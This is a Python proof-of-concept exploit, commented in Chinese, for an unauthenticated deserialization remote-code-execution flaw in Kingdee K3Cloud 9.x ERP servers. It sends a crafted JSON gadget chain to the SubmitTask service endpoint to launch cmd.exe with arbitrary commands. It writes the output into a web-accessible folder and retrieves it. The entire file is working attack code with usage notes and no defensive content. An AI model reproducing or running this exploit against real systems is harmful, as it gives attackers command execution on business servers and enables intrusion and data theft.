#!/usr/bin/env python3
"""
金蝶云星空 K3Cloud 9.x BackAppService.SubmitTask 反序列化 RCE (带命令回显)
本机 9.0.553.10 实测: 默认配置、未认证、反序列化阶段执行
用法:
  python poc_k3cloud_91.py http://127.0.0.1 tasklist /SVC
回显原理: 命令输出重定向到 WebSite\\tempfilePath\\ (应用池可写 + web 可读), GET 取回
注意:
  - ObjectType 必须完整 AQN; hint 键为 ___InstClassType__(三下划线, 旧版目标改两下划线)
  - Cmd 头保持干净(不含 > & \\ 等 shell 元字符)
"""
import json, os, sys, time, urllib.request

TARGET = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1").rstrip("/")
ARGS = sys.argv[2:] or ["whoami"]

URL = TARGET + "/k3cloud/Kingdee.BOS.ServiceFacade.ServicesStub.Computing.BackAppService.SubmitTask.common.kdsvc"
OUT = r"C:\Program Files (x86)\Kingdee\K3Cloud\WebSite\tempfilePath\k3echo.txt"
OUT_URL = TARGET + "/k3cloud/tempfilePath/k3echo.txt"
CMD = '/c ' + ' '.join(ARGS) + ' > "' + OUT + '" 2>&1'

HINT = ("Kingdee.BOS.BusinessEntity.ResultInfo`1[[System.Windows.Data.ObjectDataProvider, "
        "PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], "
        "Kingdee.BOS.BusinessEntity")
OT = ("System.Diagnostics.Process, System, Version=4.0.0.0, "
      "Culture=neutral, PublicKeyToken=b77a5c561934e089")

task = {"___InstClassType__": HINT,
        "Result": {"MethodParameters": ["cmd.exe", CMD], "MethodName": "Start", "ObjectType": OT}}

try: os.remove(OUT)
except OSError: pass

req = urllib.request.Request(URL, data=json.dumps({"task": task}).encode("utf-8"),
    headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0", "Cmd": "cmd"},
    method="POST")
with urllib.request.urlopen(req, timeout=180) as r:
    print("[*] exploit sent, status", r.status, "(cast 错误=成功签名)")

for _ in range(8):
    time.sleep(2)
    if os.path.exists(OUT):
        break

print("[*] 命令输出:")
try:
    with urllib.request.urlopen(OUT_URL, timeout=30) as r:
        print(r.read().decode("gbk", "replace"))
except Exception as e:
    print("    回显读取失败:", e)
